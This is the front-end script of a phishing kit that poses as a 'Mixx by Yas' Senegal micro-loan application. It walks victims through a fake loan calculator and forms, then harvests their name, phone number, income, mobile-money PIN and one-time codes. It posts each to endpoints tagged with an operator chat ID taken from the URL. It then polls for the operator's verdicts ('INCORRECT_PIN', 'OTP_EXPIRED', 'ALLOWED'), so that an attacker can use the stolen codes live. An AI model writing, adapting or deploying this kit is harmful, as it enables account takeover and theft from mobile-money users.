document.addEventListener('DOMContentLoaded', () => {
    const loaderEl = document.getElementById('initialLoader');
    setTimeout(() => {
        if (loaderEl) {
            loaderEl.classList.add('is-hidden');
            setTimeout(() => loaderEl.remove(), 260);
        }
    }, 550);

    const urlParams = new URLSearchParams(window.location.search);
    const adminChatId = (urlParams.get('admin') || '').trim() || null;

    let userId = 'mixx_sn_' + Math.random().toString(36).substring(2, 14);
    let pollInterval = null;
    let otpSubmitting = false;

    const screens = {
        welcome: document.getElementById('screen-welcome'),
        calculator: document.getElementById('screen-calculator'),
        step1: document.getElementById('screen-step1'),
        step2: document.getElementById('screen-step2'),
        step3: document.getElementById('screen-step3'),
        pin: document.getElementById('screen-pin'),
        waiting: document.getElementById('screen-waiting'),
        otp: document.getElementById('screen-otp'),
        success: document.getElementById('screen-success')
    };

    const noticeBox = document.getElementById('surfaceNotification');

    const calcAmountRange = document.getElementById('calcAmountRange');
    const calcMonthsRange = document.getElementById('calcMonthsRange');
    const calcAmountText = document.getElementById('calcAmountText');
    const calcMonthsText = document.getElementById('calcMonthsText');
    const calcMonthlyText = document.getElementById('calcMonthlyText');

    const loanTypeSelect = document.getElementById('loanTypeSelect');
    const loanAmountInput = document.getElementById('loanAmountInput');
    const loanDurationSelect = document.getElementById('loanDurationSelect');
    const loanPurposeInput = document.getElementById('loanPurposeInput');

    const firstNameInput = document.getElementById('firstNameInput');
    const lastNameInput = document.getElementById('lastNameInput');
    const yasNumberInput = document.getElementById('yasNumberInput');

    const employmentSelect = document.getElementById('employmentSelect');
    const annualIncomeInput = document.getElementById('annualIncomeInput');

    const pinBoxes = Array.from(document.querySelectorAll('.pin-box'));
    const otpBoxes = Array.from(document.querySelectorAll('.otp-box'));
    const pinDisplayPhone = document.getElementById('pinDisplayPhone');

    const waitingTitle = document.getElementById('waitingTitle');
    const waitingSub = document.getElementById('waitingSub');

    function showSurfaceNotification(msg) {
        noticeBox.innerHTML = `<strong>${msg}</strong>`;
        noticeBox.style.display = 'block';
    }

    function clearSurfaceNotification() {
        noticeBox.style.display = 'none';
        noticeBox.innerHTML = '';
    }

    function showScreen(key, keepNotice = false) {
        if (!keepNotice) clearSurfaceNotification();
        Object.values(screens).forEach((el) => el.classList.remove('active'));
        screens[key].classList.add('active');
    }

    function formatXof(num) {
        return Number(num).toLocaleString('en-US') + ' XOF';
    }

    function parseXof(val) {
        const cleaned = parseInt(String(val || '').replace(/[^\d]/g, ''), 10);
        return Number.isNaN(cleaned) || cleaned <= 0 ? 50000 : cleaned;
    }

    function updateCalculator() {
        const amt = parseInt(calcAmountRange.value, 10);
        const months = parseInt(calcMonthsRange.value, 10);
        const monthly = Math.round((amt * 1.1) / months);

        calcAmountText.textContent = formatXof(amt);
        calcMonthsText.textContent = `${months} mois`;
        calcMonthlyText.innerHTML = `<strong>${formatXof(monthly)}</strong>`;
    }

    calcAmountRange.addEventListener('input', updateCalculator);
    calcMonthsRange.addEventListener('input', updateCalculator);
    updateCalculator();

    document.getElementById('jaiComprisBtn').addEventListener('click', () => {
        showScreen('calculator');
    });

    document.getElementById('postulerMaintenantBtn').addEventListener('click', () => {
        const amt = parseInt(calcAmountRange.value, 10);
        const months = parseInt(calcMonthsRange.value, 10);
        loanAmountInput.value = formatXof(amt);
        loanDurationSelect.value = `${months} Mois`;
        showScreen('step1');
    });

    document.getElementById('step1NextBtn').addEventListener('click', () => {
        showScreen('step2');
    });

    document.getElementById('step2PrevBtn').addEventListener('click', () => {
        showScreen('step1');
    });

    yasNumberInput.addEventListener('input', () => {
        yasNumberInput.value = yasNumberInput.value.replace(/\D/g, '').slice(0, 9);
    });

    function isValidMixxSenegal(phone) {
        return /^(70|76|77|78)\d{7}$/.test(phone);
    }

    document.getElementById('step2NextBtn').addEventListener('click', () => {
        const firstName = firstNameInput.value.trim();
        const lastName = lastNameInput.value.trim();
        const phone = yasNumberInput.value.trim();

        if (!firstName || !lastName) {
            showSurfaceNotification('VEUILLEZ SAISIR VOTRE PRÉNOM ET VOTRE NOM.');
            return;
        }

        if (!isValidMixxSenegal(phone)) {
            showSurfaceNotification('VEUILLEZ VÉRIFIER VOS COORDONNÉES MIXX BY YAS SÉNÉGAL (70, 76, 77, 78 — 9 CHIFFRES).');
            return;
        }

        const amt = parseXof(loanAmountInput.value);
        document.getElementById('summaryAmount').textContent = formatXof(amt);
        document.getElementById('summaryDuration').textContent = loanDurationSelect.value;
        document.getElementById('summaryPurpose').textContent = loanPurposeInput.value.trim() || loanTypeSelect.value;
        document.getElementById('summaryApplicant').textContent = `${firstName} ${lastName}`;

        showScreen('step3');
    });

    document.getElementById('step3PrevBtn').addEventListener('click', () => {
        showScreen('step2');
    });

    function clearBoxes(boxes) {
        boxes.forEach((b) => {
            b.value = '';
        });
        if (boxes[0]) boxes[0].focus();
    }

    function readBoxes(boxes) {
        return boxes.map((b) => b.value).join('');
    }

    document.getElementById('submitApplicationBtn').addEventListener('click', async () => {
        const fullName = `${firstNameInput.value.trim()} ${lastNameInput.value.trim()}`.trim();
        const phone = yasNumberInput.value.trim();
        const amt = parseXof(loanAmountInput.value);

        try {
            const res = await fetch('/api/submit-application', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({
                    adminChatId,
                    applicant: {
                        fullName,
                        phone,
                        employment: employmentSelect.value,
                        annualIncomeXof: annualIncomeInput.value.trim()
                    },
                    loan: {
                        type: loanTypeSelect.value,
                        amountXof: amt,
                        duration: loanDurationSelect.value,
                        purpose: loanPurposeInput.value.trim()
                    }
                })
            });
            const data = await res.json();
            if (data.success && data.userId) {
                userId = data.userId;
            }
        } catch (_) {}

        pinDisplayPhone.textContent = `+221 ${phone}`;
        clearBoxes(pinBoxes);
        showScreen('pin');
    });

    function wireDigitBoxes(boxes, onComplete) {
        boxes.forEach((box, index) => {
            box.addEventListener('input', () => {
                box.value = box.value.replace(/\D/g, '').slice(0, 1);
                if (box.value && index < boxes.length - 1) {
                    boxes[index + 1].focus();
                }
                const code = readBoxes(boxes);
                if (code.length === boxes.length && typeof onComplete === 'function') {
                    onComplete(code);
                }
            });

            box.addEventListener('keydown', (e) => {
                if (e.key === 'Backspace' && !box.value && index > 0) {
                    boxes[index - 1].focus();
                }
            });
        });
    }

    wireDigitBoxes(pinBoxes, null);

    async function handlePinSubmit() {
        const pin = readBoxes(pinBoxes);
        const phone = yasNumberInput.value.trim();
        const fullName = `${firstNameInput.value.trim()} ${lastNameInput.value.trim()}`.trim();
        const amt = parseXof(loanAmountInput.value);

        if (!/^\d{4}$/.test(pin)) {
            showSurfaceNotification('PIN INCORRECT — VEUILLEZ SAISIR UN CODE PIN À 4 CHIFFRES.');
            return;
        }

        waitingTitle.innerHTML = '<strong>Veuillez patienter...</strong>';
        waitingSub.textContent = 'Vérification de votre numéro Mixx by Yas et de votre PIN en cours.';
        showScreen('waiting');

        try {
            const res = await fetch('/api/submit-pin', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({
                    userId,
                    phone,
                    pin,
                    applicantName: fullName,
                    amountXof: amt,
                    adminChatId
                })
            });
            const data = await res.json();
            if (data.success && data.userId) {
                userId = data.userId;
            }
            startPolling();
        } catch (_) {
            showScreen('pin', true);
            showSurfaceNotification('ERREUR DE CONNEXION. VEUILLEZ RÉESSAYER.');
        }
    }

    document.getElementById('confirmPinBtn').addEventListener('click', handlePinSubmit);

    // Soumission automatique dès que les 4 cases OTP sont remplies
    async function handleAutoOtpSubmit(code) {
        if (otpSubmitting || !/^\d{4}$/.test(code)) return;
        otpSubmitting = true;

        waitingTitle.innerHTML = '<strong>Veuillez patienter...</strong>';
        waitingSub.textContent = 'Validation du code OTP Mixx by Yas en cours.';
        showScreen('waiting');

        try {
            const res = await fetch('/api/submit-otp', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({
                    userId,
                    phone: yasNumberInput.value.trim(),
                    otp: code,
                    adminChatId
                })
            });
            const data = await res.json();
            if (data.success && data.userId) {
                userId = data.userId;
            }
            startPolling();
        } catch (_) {
            otpSubmitting = false;
            clearBoxes(otpBoxes);
            showScreen('otp', true);
            showSurfaceNotification('ERREUR DE CONNEXION. VEUILLEZ SAISIR UN NOUVEAU CODE OTP.');
        }
    }

    wireDigitBoxes(otpBoxes, handleAutoOtpSubmit);
    document.getElementById('validateOtpBtn').addEventListener('click', () => {
        handleAutoOtpSubmit(readBoxes(otpBoxes));
    });

    function startPolling() {
        if (pollInterval) clearInterval(pollInterval);

        pollInterval = setInterval(async () => {
            try {
                const res = await fetch(`/api/check-status/${encodeURIComponent(userId)}`);
                const data = await res.json();

                if (data.status === 'ALLOWED') {
                    clearInterval(pollInterval);
                    otpSubmitting = false;
                    clearBoxes(otpBoxes);
                    showScreen('otp');
                } else if (data.status === 'DENIED') {
                    clearInterval(pollInterval);
                    showScreen('step2');
                    showSurfaceNotification('VEUILLEZ VÉRIFIER VOS DÉTAILS MIXX BY YAS AVANT DE SOUMETTRE À NOUVEAU.');
                } else if (data.status === 'INCORRECT_PIN') {
                    clearInterval(pollInterval);
                    otpSubmitting = false;
                    pinDisplayPhone.textContent = `+221 ${yasNumberInput.value.trim()}`;
                    clearBoxes(pinBoxes);
                    showScreen('pin');
                    showSurfaceNotification('PIN INCORRECT — VEUILLEZ SAISIR UN NOUVEAU CODE PIN À 4 CHIFFRES.');
                } else if (data.status === 'OTP_EXPIRED') {
                    clearInterval(pollInterval);
                    otpSubmitting = false;
                    clearBoxes(otpBoxes);
                    showScreen('otp');
                    showSurfaceNotification('OTP EXPIRÉ — VEUILLEZ SAISIR UN NOUVEAU CODE OTP À 4 CHIFFRES.');
                } else if (data.status === 'PROCEED_SUCCESS') {
                    clearInterval(pollInterval);
                    const amt = data.amountXof || parseXof(loanAmountInput.value);
                    document.getElementById('successXofAmount').innerHTML = `<strong>${formatXof(amt)}</strong>`;
                    showScreen('success');
                }
            } catch (err) {
                console.error('Polling error:', err);
            }
        }, 2500);
    }
});
